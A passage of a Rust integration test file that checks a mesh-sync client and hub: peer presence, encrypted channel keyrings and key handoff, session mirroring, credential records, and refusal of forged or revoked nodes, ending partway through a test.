//! Two nodes and a real hub router, all in one process. The clients' loops are
//! not spawned; the test drives `drain_once` / `pull_once` so every step is
//! deterministic.

#[path = "support/mod.rs"]
mod support;
use support::state;

use std::sync::Arc;

use hub::store::{FrameStore, MemberStore};
use proto::envelope::DataKey;
use proto::frame::{Envelope, Payload, MESH_CHANNEL};
use proto::keyring::Keyring;
use proto::keys::Identity;
use serde_json::json;
use tracon::config::Config;
use tracon::mesh::client::MeshClient;
use tracon::mesh::HubState;
use tracon::store::{now_ms, NewEvent, PolicyRolloutRow, Store};
use tracon::stream::{Bus, Frame};

struct Node {
    id: Identity,
    store: Arc<Store>,
    bus: Bus,
    client: Arc<MeshClient>,
}

/// POST one frame the way a node does, so a test can send bytes no node would
/// build.
async fn post_frame(id: &Identity, hub_url: &str, env: &Envelope) -> (u16, String) {
    let body = serde_json::to_vec(env).unwrap();
    let ts = (now_ms() / 1000).max(0) as u64;
    let mut req = reqwest::Client::new().post(format!("{hub_url}/v0/frames"));
    for (k, v) in proto::auth::signed_headers(id, "POST", "/v0/frames", &body, ts) {
        req = req.header(k, v);
    }
    let res = req
        .header("content-type", "application/json")
        .body(body)
        .send()
        .await
        .unwrap();
    (res.status().as_u16(), res.text().await.unwrap_or_default())
}

/// The next frame that is not the hub-state banner update.
async fn next_frame(rx: &mut tokio::sync::broadcast::Receiver<Frame>) -> Frame {
    loop {
        // The frame is published from another task; a non-blocking receive
        // here would be a race, not a check.
        let f = tokio::time::timeout(std::time::Duration::from_secs(5), rx.recv())
            .await
            .expect("a frame before the deadline")
            .expect("the bus is open");
        if !matches!(f, Frame::Mesh(_)) {
            return f;
        }
    }
}

fn node(seed: u8, name: &str, hub: &str, rings: &[(&str, Keyring)]) -> Node {
    let id = Identity::from_seed(&[seed; 32]);
    let store = Arc::new(Store::open_in_memory().unwrap());
    store
        .put_node(&{
            let mut r = support::rows::node_row(&id.node_id(), name);
            r.x25519_pub = Some(id.x25519_hex());
            r
        })
        .unwrap();
    for (c, ring) in rings {
        store.channel_put(c, &ring.to_bytes(), "{}").unwrap();
        store.node_channel_add(&id.node_id(), c).unwrap();
    }
    let bus = Bus::new();
    let mut cfg = Config::default();
    cfg.mesh.hub_url = Some(hub.to_string());
    let client = MeshClient::new(
        Identity::from_seed(&[seed; 32]),
        hub,
        store.clone(),
        bus.clone(),
        Arc::new(cfg),
        Default::default(),
    );
    Node {
        id,
        store,
        bus,
        client,
    }
}

/// Two nodes sharing `@mesh` and `personal`; B's rings are handoffs from A.
async fn pair() -> (Node, Node) {
    let (a, b, _) = pair_managed().await;
    (a, b)
}

/// As [`pair`], over a hub whose member and frame stores the test keeps, for
/// revoking a member or planting a frame no honest node would post.
async fn pair_managed() -> (Node, Node, support::mesh::TestHub) {
    let a_id = Identity::from_seed(&[1u8; 32]);
    let b_id = Identity::from_seed(&[2u8; 32]);
    let test_hub = support::mesh::start_hub_managed(
        &[
            (&a_id, &[MESH_CHANNEL, "personal", "secret"][..]),
            (&b_id, &[MESH_CHANNEL, "personal", "secret"][..]),
        ],
        0,
    )
    .await;
    let hub = test_hub.url.clone();
    let mesh_ring = Keyring::genesis(&a_id.x25519_public(), &DataKey::generate());
    let personal_ring = Keyring::genesis(&a_id.x25519_public(), &DataKey::generate());
    let secret_ring = Keyring::genesis(&a_id.x25519_public(), &DataKey::generate());
    let b_mesh = mesh_ring.wrap_for(&a_id, &b_id.x25519_public()).unwrap();
    let b_personal = personal_ring
        .wrap_for(&a_id, &b_id.x25519_public())
        .unwrap();
    // B is a hub member of `secret` but was never handed its key.
    let b_secret = Keyring::genesis(&b_id.x25519_public(), &DataKey::generate());
    let a = node(
        1,
        "alpha",
        &hub,
        &[
            (MESH_CHANNEL, mesh_ring),
            ("personal", personal_ring),
            ("secret", secret_ring),
        ],
    );
    let b = node(
        2,
        "beta",
        &hub,
        &[
            (MESH_CHANNEL, b_mesh),
            ("personal", b_personal),
            ("secret", b_secret),
        ],
    );
    (a, b, test_hub)
}

/// Read the member list until `check` holds, for a hub that learns of a
/// stream opening or closing on its own time.
async fn until(node: &Node, check: impl Fn(&Node) -> bool) {
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
    loop {
        node.client.refresh_members().await.unwrap();
        if check(node) {
            return;
        }
        assert!(
            std::time::Instant::now() < deadline,
            "member list never settled"
        );
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
}

#[tokio::test]
async fn hello_makes_a_peer_known_and_its_event_stream_makes_it_reachable() {
    state::isolate();
    let (a, b) = pair().await;
    let mut b_sub = b.bus.subscribe();
    assert!(a.client.hello().await.unwrap());
    assert_eq!(b.client.pull_once().await.unwrap(), 1);
    let peer = b.store.get_node(&a.id.node_id()).unwrap().unwrap();
    assert_eq!(peer.name, "alpha");
    assert_eq!(peer.is_self, 0);
    // A hello is news about the peer, not presence: it is not connected.
    assert_eq!(peer.reachable, 0);
    let f = next_frame(&mut b_sub).await;
    assert!(matches!(f, Frame::Node(ref v) if v["id"] == a.id.node_id() && v["is_self"] == false));
    assert!(matches!(b.client.snapshot().hub, HubState::Connected));

    // A holds its events stream: the hub lists it connected, and B marks it
    // reachable with the hub's last-seen.
    let listening = {
        let client = a.client.clone();
        tokio::spawn(async move { client.sse_once().await })
    };
    let peer_id = a.id.node_id();
    until(&b, |b| b.client.peer_reachable(&peer_id)).await;
    assert!(b
        .store
        .get_node(&peer_id)
        .unwrap()
        .unwrap()
        .last_seen_ms
        .is_some());
    loop {
        if matches!(next_frame(&mut b_sub).await, Frame::Node(ref v) if v["reachable"] == true) {
            break;
        }
    }

    // A's stream ends: B dims it, and says so.
    listening.abort();
    until(&b, |b| !b.client.peer_reachable(&peer_id)).await;
    loop {
        if matches!(next_frame(&mut b_sub).await, Frame::Node(ref v) if v["reachable"] == false) {
            break;
        }
    }
    // A hello now does not bring it back.
    assert!(a.client.hello_at(now_ms() + 31 * 60_000).await.unwrap());
    b.client.pull_once().await.unwrap();
    assert!(!b.client.peer_reachable(&peer_id));
    // A's own hello echoed back changes nothing on A.
    assert_eq!(a.client.pull_once().await.unwrap(), 0);
}

#[tokio::test]
async fn a_hello_is_sent_when_it_says_something_new_or_after_half_an_hour() {
    state::isolate();
    let (a, b) = pair().await;
    let now = now_ms();
    assert!(a.client.hello_at(now).await.unwrap());
    // Nothing new: not sent again, however often asked within the half hour.
    assert!(!a.client.hello_at(now + 1_000).await.unwrap());
    assert!(!a.client.hello_at(now + 29 * 60_000).await.unwrap());
    // Only the time of the boundary check moved: still no news.
    let mut row = a.store.get_node(&a.id.node_id()).unwrap().unwrap();
    row.checked_at_ms = Some(now + 5);
    a.store.put_node(&row).unwrap();
    assert!(!a.client.hello_at(now + 29 * 60_000).await.unwrap());
    // Half an hour on, it is said again.
    assert!(a.client.hello_at(now + 30 * 60_000).await.unwrap());
    // Something new is said at once.
    row.name = "alpha-renamed".into();
    a.store.put_node(&row).unwrap();
    assert!(a.client.hello_at(now + 30 * 60_000 + 1).await.unwrap());
    assert_eq!(b.client.pull_once().await.unwrap(), 3);
    let peer = b.store.get_node(&a.id.node_id()).unwrap().unwrap();
    assert_eq!(peer.name, "alpha-renamed");
}

/// A running node reads the member list again as soon as the hub pokes
/// `members`, not at its next periodic refresh minutes later.
#[tokio::test]
async fn a_members_poke_refreshes_presence_at_once() {
    state::isolate();
    let (a, b) = pair().await;
    // B runs its loops, holding its own events stream.
    let _tap = b.client.spawn();
    let peer_id = a.id.node_id();
    // Let B's first member read, from its loops starting, go by first.
    tokio::time::sleep(std::time::Duration::from_millis(300)).await;
    assert!(!b.client.peer_reachable(&peer_id));
    let listening = {
        let client = a.client.clone();
        tokio::spawn(async move { client.sse_once().await })
    };
    // The periodic refresh is five heartbeats (minutes) away; only the poke
    // can bring this within the deadline.
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
    while !b.client.peer_reachable(&peer_id) {
        assert!(
            std::time::Instant::now() < deadline,
            "no refresh on the members poke"
        );
        tokio::time::sleep(std::time::Duration::from_millis(25)).await;
    }
    listening.abort();
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
    while b.client.peer_reachable(&peer_id) {
        assert!(
            std::time::Instant::now() < deadline,
            "no refresh on the members poke"
        );
        tokio::time::sleep(std::time::Duration::from_millis(25)).await;
    }
}

#[tokio::test]
async fn sessions_and_events_mirror_once_and_reach_the_bus() {
    state::isolate();
    let (a, b) = pair().await;
    let mut b_sub = b.bus.subscribe();
    let row = support::rows::session_row("s1", &a.id.node_id(), "personal");
    a.store.insert_session(&row).unwrap();
    a.client.on_frame(&Frame::Session(Box::new(row.clone())));
    let ev = Frame::Event {
        seq: 7,
        node_id: a.id.node_id(),
        session_id: "s1".into(),
        kind: "message".into(),
        ref_id: None,
        payload: json!({"text": "hi"}),
        at_ms: 5,
    };
    a.client.on_frame(&ev);
    a.client.on_frame(&ev); // the same persisted event, published twice
    assert_eq!(a.client.snapshot().queued, 3);
    assert_eq!(a.client.drain_once().await.unwrap(), 3);
    assert_eq!(a.client.snapshot().queued, 0);

    let applied = b.client.pull_once().await.unwrap();
    eprintln!("B snapshot after pull: {:?}", b.client.snapshot());
    eprintln!(
        "B cursors: {:?} {:?}",
        b.store.cursor_get("personal"),
        b.store.cursor_get("@mesh")
    );
    assert_eq!(applied, 2);
    let mirrored = b.store.get_session("s1").unwrap().unwrap();
    assert_eq!(mirrored.node_id, a.id.node_id());
    assert_eq!(mirrored.channel, "personal");
    let events = b.store.events_after("s1", -1, 10).unwrap();
    assert_eq!(events.len(), 1);
    assert_eq!(events[0].node_id, a.id.node_id());
    assert!(matches!(next_frame(&mut b_sub).await, Frame::Session(_)));
    assert!(
        matches!(b_sub.try_recv().unwrap(), Frame::Event { node_id, seq, .. } if node_id == a.id.node_id() && seq == 1)
    );
    assert!(b_sub.try_recv().is_err());
    // Nothing mirrored went back out.
    assert_eq!(b.client.snapshot().queued, 0);

    // A pull with nothing new is a no-op, and a re-pull after a cursor reset
    // is deduplicated by frame id.
    assert_eq!(b.client.pull_once().await.unwrap(), 0);
    b.store.cursor_set("personal", 0).unwrap();
    assert_eq!(b.client.pull_once().await.unwrap(), 0);
    assert_eq!(b.store.events_after("s1", -1, 10).unwrap().len(), 1);
}

#[tokio::test]
async fn a_peer_cannot_speak_for_another_node_and_unknown_keys_are_counted() {
    state::isolate();
    let (a, b) = pair().await;
    // A claims a session belongs to B.
    let row = support::rows::session_row("forged", &b.id.node_id(), "personal");
    a.client
        .enqueue("personal", None, &Payload::Session(json!(row)))
        .unwrap();
    a.client.drain_once().await.unwrap();
    assert_eq!(b.client.pull_once().await.unwrap(), 0);
    assert!(b.store.get_session("forged").unwrap().is_none());
    let s = b.client.snapshot();
    assert_eq!(s.undecryptable, 0);
    assert!(s
        .last_refusal
        .as_deref()
        .unwrap()
        .contains("spoke for another node"));

    // A also sends on a channel B has the wrong key for: counted, not applied.
    a.client
        .enqueue(
            "secret",
            None,
            &Payload::Node(json!({"id": a.id.node_id()})),
        )
        .unwrap();
    a.client.drain_once().await.unwrap();
    assert_eq!(b.client.pull_once().await.unwrap(), 0);
    assert_eq!(b.client.snapshot().undecryptable, 1);
}

#[tokio::test]
async fn queue_frames_expire_answered_requests_and_snapshots_close_lost_sessions() {
    state::isolate();
    let (a, b) = pair().await;
    let row = support::rows::session_row("s1", &a.id.node_id(), "personal");
    a.store.insert_session(&row).unwrap();
    a.client.on_frame(&Frame::Session(Box::new(row.clone())));
    let perm = tracon::store::PermissionRow {
        id: "p1".into(),
        session_id: Some("s1".into()),
        node_id: a.id.node_id(),
        rpc_id: 1,
        tool_call_id: None,
        title: "Run tests".into(),
        kind: Some("shell".into()),
        raw_input: None,
        options: "[]".into(),
        state: "new".into(),
        answer_option_id: None,
        created_ms: 1,
        created_mono_ms: 0,
        resolved_mono_ms: None,
        expires_ms: now_ms() + 60_000,
    };
    a.store.insert_permission(&perm).unwrap();
    a.client.on_frame(&Frame::Queue {
        waiting: vec![perm.clone().into()],
    });
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert_eq!(b.store.open_permissions().unwrap().len(), 1);

    // Answered on A: the next queue frame no longer lists it.
    a.store
        .resolve_permission("p1", "answered", Some("allow"), 1)
        .unwrap();
    a.client.on_frame(&Frame::Queue { waiting: vec![] });
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    assert!(b.store.open_permissions().unwrap().is_empty());

    // A's snapshot omits s1: it was lost on the owner, so B closes it.
    a.store
        .update_session(
            "s1",
            tracon::store::SessionPatch {
                state: Some("closed".into()),
                ..Default::default()
            },
        )
        .unwrap();
    // A snapshot goes only to a channel another node shares: A learns B's
    // channels from the member list.
    a.client.refresh_members().await.unwrap();
    a.client.send_snapshots();
    a.client.drain_once().await.unwrap();
    b.client.pull_once().await.unwrap();
    let s = b.store.get_session("s1").unwrap().unwrap();
    assert_eq!(s.state, "closed");
    assert_eq!(s.last_error.as_deref(), Some("lost on owner"));
}

/// A snapshot is sent on a channel only when another node shares it, and
/// again only when the state or the members changed, or it is an hour old.
#[tokio::test]
async fn snapshots_go_only_where_read_and_only_when_changed() {
    state::isolate();
    let (a, b) = pair().await;
    let t = now_ms();
    // Before the member list arrives, A knows of no other node anywhere.
    assert!(a.client.send_snapshots_at(t).is_empty());
    a.client.refresh_members().await.unwrap();
    let mut first = a.client.send_snapshots_at(t);
    first.sort();
    assert_eq!(
        first,
        vec![MESH_CHANNEL.to_string(), "personal".into(), "secret".into()]
    );
    // Nothing changed: nothing goes out, until the refresh interval passes.
    assert!(a.client.send_snapshots_at(t + 60_000).is_empty());
    let refresh = tracon::mesh::client::SNAPSHOT_REFRESH_MS;
    assert_eq!(a.client.send_snapshots_at(t + refresh).len(), 3);
    // A change on one channel sends that channel's alone.
    a.store
        .insert_session(&support::rows::session_row(
            "s9",
            &a.id.node_id(),
            "personal",
        ))
        .unwrap();
    assert_eq!(
        a.client.send_snapshots_at(t + refresh + 1),
        vec!["personal".to_string()]
    );
    // A channel no other node shares gets none, and the first after a node
    // joins it goes out.
    a.store
        .node_channels_set(&b.id.node_id(), &[MESH_CHANNEL.into()])
        .unwrap();
    assert!(a.client.send_snapshots_at(t + refresh + 2).is_empty());
    a.store
        .node_channels_set(&b.id.node_id(), &[MESH_CHANNEL.into(), "secret".into()])
        .unwrap();
    assert_eq!(
        a.client.send_snapshots_at(t + refresh + 3),
        vec!["secret".to_string()]
    );
}

/// A decided outcome carries its checks but not the approved body, and
/// applying one leaves a peer's copy of the body as it was.
#[test]
fn decided_outcomes_carry_checks_but_not_bodies() {
    let owner = Store::open_in_memory().unwrap();
    let mut r = support::rows::review_row("r1", "s1", "approved");
    r.session_id = None;
    r.edited_body = Some("the approved body".repeat(200));
    r.checks_json = Some("[{\"name\":\"ci\"}]".into());
    owner.insert_review(&r).unwrap();
    let outcomes = owner
        .decided_review_outcomes("n1", "personal", 0, 200)
        .unwrap();
    assert_eq!(outcomes.len(), 1);
    let wire = serde_json::to_value(&outcomes[0]).unwrap();
    assert!(wire.get("edited_body").is_none(), "{wire}");
    assert_eq!(wire["checks_json"], "[{\"name\":\"ci\"}]", "{wire}");

    let peer = Store::open_in_memory().unwrap();
    let mut mirrored = support::rows::review_row("r1", "s1", "new");
    mirrored.session_id = None;
    mirrored.edited_body = Some("held here".into());
    mirrored.checks_json = Some("[]".into());
    peer.insert_review(&mirrored).unwrap();
    assert!(peer
        .apply_review_outcome("n1", "personal", &outcomes[0])
        .unwrap());
    let after = peer.get_review("r1").unwrap().unwrap();
    assert_eq!(after.state, "approved");
    assert_eq!(after.edited_body.as_deref(), Some("held here"));
    assert_eq!(after.checks_json.as_deref(), Some("[{\"name\":\"ci\"}]"));
}

#[tokio::test]
async fn outbox_survives_a_hub_outage_and_members_are_learned() {
    state::isolate();
    let a_id = Identity::from_seed(&[1u8; 32]);
    let b_id = Identity::from_seed(&[2u8; 32]);
    // A points at a hub that is not listening yet.
    let ring = Keyring::genesis(&a_id.x25519_public(), &DataKey::generate());
    let a = node(
        1,
        "alpha",
        "http://127.0.0.1:1",
        &[(MESH_CHANNEL, ring.clone())],
    );
    a.client
        .enqueue(
            MESH_CHANNEL,
            None,
            &Payload::Node(json!({"id": a_id.node_id()})),
        )
        .unwrap();
    assert!(a.client.drain_once().await.is_err());
    assert_eq!(a.client.snapshot().queued, 1);
    assert!(matches!(
        a.client.snapshot().hub,
        HubState::Unreachable { .. }
    ));

    // The real hub comes up; a fresh client on the same store drains it.
    let hub =
        support::mesh::start_hub(&[(&a_id, &[MESH_CHANNEL]), (&b_id, &[MESH_CHANNEL, "work"])])
            .await;
    let mut cfg = Config::default();
    cfg.mesh.hub_url = Some(hub.clone());
    let client = MeshClient::new(
        Identity::from_seed(&[1u8; 32]),
        &hub,
        a.store.clone(),
        a.bus.clone(),
        Arc::new(cfg),
        Default::default(),
    );
    assert_eq!(client.drain_once().await.unwrap(), 1);
    assert_eq!(client.snapshot().queued, 0);
    assert!(matches!(client.snapshot().hub, HubState::Connected));

    assert_eq!(client.refresh_members().await.unwrap(), 1);
    assert_eq!(
        a.store.node_channels(&b_id.node_id()).unwrap(),
        vec!["@mesh", "work"]
    );
    let placeholder = a.store.get_node(&b_id.node_id()).unwrap().unwrap();
    assert_eq!(placeholder.state, "unknown");
    assert_eq!(placeholder.reachable, 0);
}

#[tokio::test]
async fn a_node_leaves_a_channel_it_has_no_key_for() {
    state::isolate();
    let a_id = Identity::from_seed(&[1u8; 32]);
    let hub =
        support::mesh::start_hub_managed(&[(&a_id, &[MESH_CHANNEL, "personal", "old"][..])], 0)
            .await;
    let ring = || Keyring::genesis(&a_id.x25519_public(), &DataKey::generate());
    let a = node(
        1,
        "alpha",
        &hub.url,
        &[(MESH_CHANNEL, ring()), ("personal", ring())],
    );
    // The hub lists `old` and the node copies that, but holds no key for it.
    a.client.refresh_members().await.unwrap();
    let mine = || a.store.node_channels(&a_id.node_id()).unwrap();
    assert_eq!(mine(), vec![MESH_CHANNEL, "old", "personal"]);
    assert_eq!(
        a.store.node_channels_keyed(&a_id.node_id()).unwrap(),
        vec![MESH_CHANNEL, "personal"]
    );
    // Nothing is attempted on `old`: there is no key to seal it with.
    let snapshots: Vec<String> = tracon::mesh::frames::snapshots(&a.store, &a_id.node_id())
        .into_iter()
        .map(|(channel, _)| channel)
        .collect();
    assert_eq!(snapshots, vec![MESH_CHANNEL, "personal"]);

    let mut cfg = Config::default();
    cfg.mesh.hub_url = Some(hub.url.clone());
    // A key held here is not dropped without being asked to.
    let held = tracon::mesh::channels::leave(&a.store, &a_id, "personal", &cfg, false).await;
    assert!(matches!(
        held,
        Err(tracon::mesh::channels::ChannelError::HoldsKey)
    ));
    tracon::mesh::channels::leave(&a.store, &a_id, "old", &cfg, false)
        .await
        .unwrap();
    let on_hub = hub.members.get(&a_id.node_id()).unwrap().unwrap().channels;
    assert_eq!(on_hub, vec![MESH_CHANNEL, "personal"]);
    // The next copy of the hub's list does not put it back.
    a.client.refresh_members().await.unwrap();
    assert_eq!(mine(), vec![MESH_CHANNEL, "personal"]);
}

#[tokio::test]
async fn a_refusal_leaves_the_hub_connected() {
    state::isolate();
    let (a, _b, hub) = pair_managed().await;
    a.client.hello().await.unwrap();
    assert!(matches!(a.client.snapshot().hub, HubState::Connected));

    // The hub answers, and says no: it is up, and the refusal is recorded.
    assert!(hub.members.remove(&a.id.node_id()).unwrap());
    // Nothing new would wait half an hour; past that, it asks.
    assert!(a.client.hello_at(now_ms() + 31 * 60_000).await.is_err());
    let snap = a.client.snapshot();
    assert!(matches!(snap.hub, HubState::Connected));
    assert_eq!(
        snap.last_refusal.as_deref(),
        Some(r#"403: {"error":"not a member of this hub"}"#)
    );
}

#[tokio::test]
async fn a_meshed_node_refuses_sessions_on_channels_without_keys() {
    state::isolate();
    use tracon::session::{Manager, NewSession, SessionError};
    let id = Identity::from_seed(&[5u8; 32]);
    let store = Arc::new(Store::open_in_memory().unwrap());
    store
        .put_node(&{
            let mut r = support::rows::node_row(&id.node_id(), "n");
            r.x25519_pub = Some(id.x25519_hex());
            r
        })
        .unwrap();
    let mut cfg = Config::default();
    cfg.mesh.hub_url = Some("http://127.0.0.1:1".into());
    let tools = Arc::new(tracon::mcp::Tools {
        broker: Default::default(),
        cfg: Arc::new(cfg.clone()),
        policy: tracon::policy::Policy::shipped_shared(),
        http: reqwest::Client::new(),
        session: Default::default(),
        upstream: Default::default(),
    });
    let manager = Manager::new(
        store.clone(),
        Bus::new(),
        Arc::new(cfg),
        id.node_id(),
        tools,
        Default::default(),
        Arc::new(tracon::runner::local::LocalBackend),
    );
    let spec = NewSession {
        origin: None,
        channel: "work".into(),
        repo_path: "/r".into(),
        branch: None,
        base: None,
        work_item_id: None,
        model: "m".into(),
        budget_tokens: None,
        initial_prompt: None,
        node_id: None,
        phase: Default::default(),
        review_id: None,
        base_sha: None,
        workspace_id: None,
        parent_session: None,
        continued_from: None,
        forked_from: None,
        harness: None,
        on_exhaustion: None,
        told_reviews: Vec::new(),
        execute_on: None,
        started_by: Default::default(),
        sessions_budget_tokens: None,
        also_read: None,
        request_id: None,
        project_id: None,
    };
    let adapter: Arc<dyn tracon::adapter::HarnessAdapter> = Arc::new(
        tracon::adapter::claude::ClaudeAdapter::new(String::from("1")),
    );
    let err = manager.create_with(spec, adapter).await.unwrap_err();
    assert!(matches!(err, SessionError::UnknownChannel(c) if c == "work"));
    let _ = NewEvent {
        session_id: String::new(),
        work_item_id: None,
        kind: String::new(),
        ref_id: None,
        payload: json!(null),
        at_ms: 0,
        mono_ms: 0,
    };
}

/// A credential is a record on its channel, sealed to the nodes that hold
/// it: a node it lists keeps the origin's copy, and drops one it does not
/// list, one bound to another channel, and one claiming another node's
/// sign-in.
#[tokio::test]
async fn a_credential_record_lands_in_the_receivers_sealed_store() {
    state::isolate();
    let (a, b) = pair().await;
    let dir = std::env::temp_dir().join(format!("tracon-mesh-cred-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let path = dir.join("credentials.sealed");
    let broker = tracon::broker::Broker::default().shared();
    b.client.set_broker(broker.clone(), path.clone());

    let pinned = tracon::broker::Credential {
        channels: vec!["personal".into()],
        nodes: vec![a.id.node_id(), b.id.node_id()],
        env: [("TOKEN".to_string(), "t".to_string())]
            .into_iter()
            .collect(),
        grant_id: Some("0190-a".into()),
        grant_origin: Some(a.id.node_id()),
        ..Default::default()
    };
    let loose = tracon::broker::Credential {
        nodes: vec![a.id.node_id()],
        ..pinned.clone()
    };
    let elsewhere = tracon::broker::Credential {
        channels: vec!["personal".into(), "work".into()],
        ..pinned.clone()
    };
    let claimed = tracon::broker::Credential {
        grant_origin: Some("another-node".into()),
        ..pinned.clone()
    };
    let rows = tracon::broker::Broker::handoff_rows(&[
        ("glab".into(), pinned.clone()),
        ("mine".into(), loose),
        ("claimed".into(), claimed),
    ]);
    a.client
        .enqueue(
            "personal",
            None,
            &Payload::CredentialRecords { credentials: rows },
        )
        .unwrap();
    // Bound to a channel too that B does not hold: B keeps it, on the one
    // it does.
    a.client.publish_credential("both", &elsewhere).unwrap();
    // Put on a channel it is not bound to.
    let off = tracon::broker::Credential {
        channels: vec!["secret".into()],
        ..pinned.clone()
    };
    a.client
        .enqueue(
            "personal",
            None,
            &Payload::CredentialRecords {
                credentials: tracon::broker::Broker::handoff_rows(&[("off".into(), off)]),
            },
        )
        .unwrap();
    a.client.drain_once().await.unwrap();

    b.client.pull_once().await.unwrap();
    let stored = broker.read().unwrap();
    assert!(stored.get("glab").is_some(), "the origin's record stored");
    assert!(stored.get("both").is_some(), "kept on the channel B holds");
    assert!(stored.get("mine").is_none(), "one not listing B dropped");
    assert!(
        stored.get("claimed").is_none(),
        "another node's sign-in dropped"
    );
    assert!(stored.get("off").is_none(), "one off its channel dropped");
    // And it is on disk, sealed under B's key, readable back.
    let back = tracon::broker::Broker::load_at(
        &path,
        &dir.join("credentials.toml"),
        &b.id.credential_store_key(),
    )
    .unwrap();
    assert!(back.get("glab").is_some());
    let _ = std::fs::remove_dir_all(&dir);
}

/// A channel key that arrives after frames sealed under it: the frames are
/// held, named to the operator, and applied the moment the key lands. Dropping
/// them would lose a peer's state with nothing to ask for it back.
#[tokio::test]
async fn a_frame_that_precedes_its_key_is_held_and_applied_when_the_key_lands() {
    state::isolate();
    let (a, b) = pair().await;
    // A rotates `personal`; its next frame is sealed under an epoch B has not
    // been handed.
    let ring =
        Keyring::from_bytes(&a.store.channel_get("personal").unwrap().unwrap().keyring).unwrap();
    let (rotated, _) = ring.rotate(&a.id.x25519_public(), 1000);
    a.store
        .channel_put("personal", &rotated.to_bytes(), "{}")
        .unwrap();
    let row = support::rows::session_row("s1", &a.id.node_id(), "personal");
    a.client
        .enqueue("personal", None, &Payload::Session(json!(row)))
        .unwrap();
    assert_eq!(a.client.drain_once().await.unwrap(), 1);

    // B cannot open it. It is held, counted, and named — not dropped.
    assert_eq!(b.client.pull_once().await.unwrap(), 0);
    assert!(b.store.get_session("s1").unwrap().is_none());
    let s = b.client.snapshot();
    assert_eq!(s.held, 1);
    assert_eq!(s.undecryptable, 1);
    assert!(
        s.last_refusal
            .as_deref()
            .unwrap()
            .contains("held until its channel key arrives"),
        "{s:?}"
    );
    // Pulling again moves the cursor past it without dropping or recounting it.
    assert_eq!(b.client.pull_once().await.unwrap(), 0);
    assert_eq!(b.client.snapshot().held, 1);
    assert_eq!(b.client.snapshot().undecryptable, 1);

    // The key arrives; what was waiting on it is applied at once.
    let handoff = tracon::mesh::enroll::handoff_payload(
        &a.store,
        &a.id,
        &b.id.x25519_public(),
        &["personal".into()],
    )
    .unwrap();
    tracon::mesh::enroll::post_direct(
        &a.id,
        &a.client.hub_url(),
        &b.id.node_id(),
        &b.id.x25519_public(),
        &handoff,
    )
    .await
    .unwrap();
    // B takes a key only from a member of the channel by its own record.
    b.client.refresh_members().await.unwrap();
    assert!(b.client.pull_once().await.unwrap() >= 1);
    let mirrored = b.store.get_session("s1").unwrap().unwrap();
    assert_eq!(mirrored.node_id, a.id.node_id());
    assert_eq!(mirrored.channel, "personal");
    assert_eq!(b.client.snapshot().held, 0);
    // And applying it once is enough: a further pull is a no-op.
    assert_eq!(b.client.pull_once().await.unwrap(), 0);
}

/// A member the hub has removed: its frames are refused where it can see the
/// reason, nothing it says reaches the mesh, no further key reaches it, and the
/// nodes that stay drop its channel grants rather than keeping a stale one.
#[tokio::test]
async fn a_removed_member_is_refused_visibly_and_is_handed_no_further_keys() {
    state::isolate();
    let (a, b, hub) = pair_managed().await;
    let (ai, bi) = (a.id.node_id(), b.id.node_id());
    // Before removal: B speaks and A hears it, and A records B's grants.
    let row = support::rows::session_row("before", &bi, "personal");
    b.store.insert_session(&row).unwrap();
    b.client
        .enqueue("personal", None, &Payload::Session(json!(row)))
        .unwrap();
    assert_eq!(b.client.drain_once().await.unwrap(), 1);
    assert_eq!(a.client.pull_once().await.unwrap(), 1);
    assert_eq!(a.client.refresh_members().await.unwrap(), 1);
    assert_eq!(
        a.store.node_channels(&bi).unwrap(),
        vec!["@mesh", "personal", "secret"]
    );

    // The lost laptop is revoked on the hub.
    assert!(hub.members.remove(&bi).unwrap());

    // B's next frame is refused, in terms B's operator can read, and dropped
    // rather than left to block everything behind it.
    let after = support::rows::session_row("after", &bi, "personal");
    b.client
        .enqueue("personal", None, &Payload::Session(json!(after)))
        .unwrap();
    assert_eq!(b.client.drain_once().await.unwrap(), 0);
    assert_eq!(b.client.snapshot().queued, 0);
    let s = b.client.snapshot();
    assert!(
        s.last_refusal
            .as_deref()
            .unwrap()
            .contains("not a member of this hub"),
        "{s:?}"
    );
    assert_eq!(a.client.pull_once().await.unwrap(), 0);
    assert!(a.store.get_session("after").unwrap().is_none());

    // A key handed to it after the removal never reaches it: B holds the same
    // `secret` keyring it started with, and its own pull is refused outright.
    let before_keys = b.store.channel_get("secret").unwrap().unwrap().keyring;
    let handoff = tracon::mesh::enroll::handoff_payload(
        &a.store,
        &a.id,
        &b.id.x25519_public(),
        &["secret".into()],
    )
    .unwrap();
    tracon::mesh::enroll::post_direct(
        &a.id,
        &a.client.hub_url(),
        &bi,
        &b.id.x25519_public(),
        &handoff,
    )
    .await
    .unwrap();
    assert_eq!(b.client.pull_once().await.unwrap(), 0);
    assert_eq!(
        b.store.channel_get("secret").unwrap().unwrap().keyring,
        before_keys
    );

    // And the member list is a snapshot, not an add list: A's record of what B
    // may speak on is cleared, so no stale row outlives the revocation.
    assert_eq!(a.client.refresh_members().await.unwrap(), 0);
    assert!(a.store.node_channels(&bi).unwrap().is_empty());
    assert!(a.client.peer_key(&bi).is_none());
    let _ = ai;
}

/// A peer that leaves a channel lists nothing there again, so the cards this
/// node mirrored from it there stayed open, and an answer went to a peer that
/// refuses it from a node no longer beside it (#610). The member list that
/// says it left closes them, with a session or without, and only there.
#[tokio::test]
async fn a_peers_cards_on_a_channel_it_left_are_closed_by_the_member_list() {
    state::isolate();
    let (a, b, hub) = pair_managed().await;
    let bi = b.id.node_id();
    assert_eq!(a.client.refresh_members().await.unwrap(), 1);
    a.store
        .upsert_session_mirror(&support::rows::session_row("s-b", &bi, "personal"))
        .unwrap();
    let card = |id: &str, session: Option<&str>| tracon::store::PermissionRow {
        id: id.into(),
        session_id: session.map(String::from),
        node_id: bi.clone(),
        rpc_id: 0,
        tool_call_id: None,
        title: "pr_comment o/r#7".into(),
        kind: None,
        raw_input: None,
        options: "[]".into(),
        state: "new".into(),
        answer_option_id: None,
        created_ms: now_ms(),
        created_mono_ms: 0,
        resolved_mono_ms: None,
        expires_ms: now_ms() + 600_000,
    };
    for (id, session, channel) in [
        ("bound", Some("s-b"), "personal"),
        ("sessionless", None, "personal"),
